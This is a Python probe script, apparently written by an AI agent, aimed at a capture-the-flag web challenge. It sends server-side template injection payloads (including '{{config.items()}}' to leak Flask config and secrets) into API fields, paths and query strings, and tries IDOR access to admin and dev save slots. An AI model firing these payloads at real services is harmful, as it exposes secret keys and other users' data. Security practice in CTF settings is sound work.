#!/usr/bin/env python3
import argparse
import hashlib
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


ROOT = Path(__file__).resolve().parent
OUT = ROOT / "ssti-session-idor-probe"
BODY_DIR = OUT / "bodies"
DEFAULT_BASE = "http://chal3.teagod.tech:8001/"
FLAG_RE = re.compile(r"(?:NHNC|FLAG|flag)\{[^}\r\n]{1,200}\}")
ACTION_RE = re.compile(r'"actionToken"\s*:\s*"([^"]+)"')
SSTI_PAYLOADS = [
    "codex08-{{7*7}}",
    "codex08-${7*7}",
    "codex08-#{7*7}",
    "codex08-<%= 7*7 %>",
    "{{config.items()}}",
]


def now_tag():
    return time.strftime("%Y%m%d-%H%M%S")


def safe_name(s):
    s = re.sub(r"^https?://", "", s)
    s = re.sub(r"[^A-Za-z0-9_.=-]+", "_", s).strip("_")
    return s[:180] or "body"


def redact(value):
    if value is None:
        return value
    return re.sub(r"([A-Za-z0-9_-]{20,})", lambda m: f"<redacted:{len(m.group(1))}>", str(value))


class Client:
    def __init__(self, timeout=7):
        self.timeout = timeout
        self.jar = CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.action_token = ""

    def request(self, method, url, body=None, headers=None, label=""):
        headers = dict(headers or {})
        headers.setdefault("User-Agent", "codex-cucumber-ssti-session-idor/08")
        if self.action_token and method != "GET":
            headers.setdefault("X-Action-Token", self.action_token)
        if body is not None and isinstance(body, str):
            body = body.encode()
        req = urllib.request.Request(url, data=body, headers=headers, method=method)
        started = time.time()
        try:
            resp = self.opener.open(req, timeout=self.timeout)
            raw = resp.read()
            status = resp.status
            hdrs = dict(resp.headers.items())
        except urllib.error.HTTPError as e:
            raw = e.read()
            status = e.code
            hdrs = dict(e.headers.items())
        except Exception as e:
            return {"label": label, "method": method, "url": url, "error": repr(e), "elapsed_ms": round((time.time() - started) * 1000, 2)}
        text = raw.decode("utf-8", "replace")
        m = ACTION_RE.search(text)
        if m:
            self.action_token = m.group(1)
        entry = {
            "label": label,
            "method": method,
            "url": url,
            "status": status,
            "elapsed_ms": round((time.time() - started) * 1000, 2),
            "headers": {k: redact(v) if k.lower() in {"set-cookie", "cookie", "authorization", "x-action-token"} else v for k, v in hdrs.items()},
            "cookies": redact([{"name": c.name, "value": c.value, "domain": c.domain, "path": c.path} for c in self.jar]),
            "body_len": len(raw),
            "body_sha256": hashlib.sha256(raw).hexdigest(),
            "body_preview": redact(text[:1200]),
            "flag_hits": FLAG_RE.findall(text),
            "reflected_payloads": [p for p in SSTI_PAYLOADS if p in text],
            "evaluated_markers": detect_eval(text),
            "body_raw": raw,
        }
        save_body(entry, label or urllib.parse.urlparse(url).path or "root")
        return entry


def detect_eval(text):
    markers = []
    if "codex08-49" in text:
        markers.append("jinja-or-template-49")
    if "SECRET_KEY" in text or "SESSION_COOKIE" in text:
        markers.append("flask-config-like")
    if "NHNC{" in text:
        markers.append("flag-like")
    return markers


def save_body(entry, label):
    raw = entry.pop("body_raw", None)
    if raw is None:
        return
    BODY_DIR.mkdir(parents=True, exist_ok=True)
    path = BODY_DIR / f"{safe_name(label)}.body"
    path.write_bytes(raw)
    entry["body_path"] = str(path.relative_to(ROOT))


def post_json(client, base, path, obj, label):
    return client.request(
        "POST",
        urllib.parse.urljoin(base, path),
        body=json.dumps(obj),
        headers={"Accept": "application/json,text/html,*/*", "Content-Type": "application/json"},
        label=label,
    )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=DEFAULT_BASE)
    args = ap.parse_args()
    base = args.base.rstrip("/") + "/"
    OUT.mkdir(parents=True, exist_ok=True)
    client = Client()
    entries = []
    entries.append(client.request("GET", base, headers={"Accept": "text/html,application/json,*/*"}, label="root"))
    entries.append(client.request("GET", urllib.parse.urljoin(base, "api/state"), headers={"Accept": "application/json,text/html,*/*"}, label="api_state"))
    live_api = any(
        e.get("status") == 200 and ("actionToken" in e.get("body_preview", "") or "flag-cucumber" in e.get("body_preview", ""))
        for e in entries
    )
    if live_api:
        # User-controlled JSON fields that prior crypto/economy lanes did not need to render.
        for payload in SSTI_PAYLOADS:
            entries.append(post_json(client, base, "api/redeem-code", {"code": payload}, f"redeem_{safe_name(payload)}"))
            entries.append(post_json(client, base, "api/trigger-event", {"id": payload}, f"event_{safe_name(payload)}"))
            entries.append(post_json(client, base, "api/buy-upgrade", {"id": payload}, f"buy_upgrade_{safe_name(payload)}"))
            entries.append(post_json(client, base, "api/buy-badge", {"id": payload}, f"buy_badge_{safe_name(payload)}"))
            entries.append(post_json(client, base, "api/buy-consumable", {"id": payload}, f"buy_consumable_{safe_name(payload)}"))
        # Error-page and query reflection checks, bounded and non-destructive.
        for payload in SSTI_PAYLOADS:
            quoted = urllib.parse.quote(payload, safe="")
            entries.append(client.request("GET", urllib.parse.urljoin(base, f"__codex08__/{quoted}"), headers={"Accept": "text/html,*/*"}, label=f"error_path_{safe_name(payload)}"))
            entries.append(client.request("GET", urllib.parse.urljoin(base, f"?name={quoted}&farm={quoted}&debug={quoted}"), headers={"Accept": "text/html,*/*"}, label=f"query_{safe_name(payload)}"))
        # IDOR/preset-save shape checks without forged save work.
        for suffix in ["?id=0", "?id=1", "?slot=0", "?slot=admin", "?user=admin", "?save=dev", "/0", "/admin", "/dev"]:
            entries.append(client.request("GET", urllib.parse.urljoin(base, "api/load" + suffix), headers={"Accept": "application/json,text/html,*/*"}, label=f"load_idor_{safe_name(suffix)}"))
    else:
        entries.append({"label": "live_api_gate", "note": "No live game API/actionToken detected; SSTI/session/IDOR payloads were not fired beyond root and /api/state."})
    summary = {
        "started_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "base": base,
        "live_api": live_api,
        "entries": entries,
    }
    out = OUT / f"summary-{now_tag()}.json"
    out.write_text(json.dumps(summary, indent=2, ensure_ascii=False))
    compact = {
        "out": str(out.relative_to(ROOT)),
        "base": base,
        "live_api": live_api,
        "entries": [
            {
                "label": e.get("label"),
                "status": e.get("status"),
                "error": e.get("error"),
                "cookies": e.get("cookies"),
                "reflected": e.get("reflected_payloads", []),
                "eval": e.get("evaluated_markers", []),
                "flag_hits": e.get("flag_hits", []),
                "preview": e.get("body_preview", "")[:250],
                "note": e.get("note", ""),
            }
            for e in entries
        ],
    }
    print(json.dumps(compact, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
